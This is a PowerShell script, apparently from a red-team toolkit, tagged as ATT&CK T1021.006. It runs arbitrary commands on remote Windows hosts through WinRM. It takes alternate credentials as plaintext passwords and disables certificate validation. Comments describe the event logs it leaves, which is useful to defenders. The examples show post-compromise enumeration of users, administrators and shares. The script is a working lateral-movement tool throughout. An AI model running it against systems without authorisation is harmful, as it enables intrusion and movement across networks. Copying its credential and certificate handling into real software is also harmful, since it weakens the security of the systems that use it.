#Requires -Version 5.1
# ATT&CK: T1021.006 - Remote Services: Windows Remote Management
# OPSEC: Triggers 4104 (ScriptBlock logging), 4624 (logon type 3 on target), 4688 on target
#        for spawned processes. WinRM traffic goes over HTTP (5985) or HTTPS (5986).
#        Microsoft-Windows-WinRM/Operational event log records all incoming sessions on target.
#        Sysmon event 3 (network connection) on initiating host.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$Target,
    [Parameter(Mandatory)][string]$Command,
    [string]$User      = "",
    [string]$Password  = "",
    [int]$Port         = 5985,
    [switch]$UseSSL,
    [string]$OutFile   = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Remote command execution via WinRM Invoke-Command. No external tools required.

.DESCRIPTION
    Uses Invoke-Command -ComputerName to run a scriptblock on a remote host over WinRM.
    Unlike WMI exec, WinRM returns command output inline to the caller — suitable for
    interactive enumeration. Supports alternate credentials, custom ports, and HTTPS.
    Requires WinRM to be enabled on the target (enabled by default on Server 2012+;
    enable with 'winrm quickconfig' or via GPO on workstations).

.PARAMETER Target
    Remote hostname or IP address.

.PARAMETER Command
    Command string to execute on the remote host as a scriptblock.

.PARAMETER User
    Username for alternate credentials (e.g. DOMAIN\user or .\localadmin).

.PARAMETER Password
    Plaintext password for alternate credentials.

.PARAMETER Port
    WinRM port. Default: 5985 (HTTP). Use 5986 with -UseSSL for HTTPS.

.PARAMETER UseSSL
    Connect over HTTPS (port 5986). Skips certificate validation for self-signed certs.

.PARAMETER OutFile
    Local file to append command output to.

.EXAMPLE
    # Run as current user
    .\winrm_exec.ps1 -Target 192.168.1.20 -Command "whoami; hostname; ipconfig"

    # Alternate credentials
    .\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-LocalUser" -User CORP\admin -Password "P@ssw0rd"

    # HTTPS, save output
    .\winrm_exec.ps1 -Target 192.168.1.20 -Command "Get-Process" -UseSSL -OutFile output.txt

    # Multi-line commands
    .\winrm_exec.ps1 -Target 192.168.1.20 -Command "net localgroup Administrators; net share"
#>

Write-Host "[*] WinRM exec → $Target:$Port" -ForegroundColor Cyan
Write-Host "    Command: $Command" -ForegroundColor White

try {
    $invokeArgs = @{
        ComputerName = $Target
        Port         = $Port
        ScriptBlock  = [scriptblock]::Create($Command)
        ErrorAction  = "Stop"
    }

    if ($User -ne "") {
        $secPwd = ConvertTo-SecureString $Password -AsPlainText -Force
        $invokeArgs["Credential"] = New-Object System.Management.Automation.PSCredential($User, $secPwd)
    }

    if ($UseSSL) {
        $invokeArgs["UseSSL"] = $true
        # Skip certificate validation for self-signed certs common in internal environments
        $invokeArgs["SessionOption"] = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
    }

    $output = Invoke-Command @invokeArgs

    Write-Host "[+] Output from $Target :" -ForegroundColor Green
    $output | ForEach-Object { Write-Host "    $_" -ForegroundColor White }

    if ($OutFile -ne "") {
        "=== $Target | $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') | $Command ===" |
            Out-File -FilePath $OutFile -Append -Encoding utf8
        $output | Out-File -FilePath $OutFile -Append -Encoding utf8
    }
} catch [System.Management.Automation.Remoting.PSRemotingTransportException] {
    Write-Host "[-] WinRM connection failed: $($_.Exception.Message)" -ForegroundColor Red
    Write-Host "    Is WinRM enabled on $Target? Run: winrm quickconfig" -ForegroundColor Yellow
    exit 1
} catch {
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}
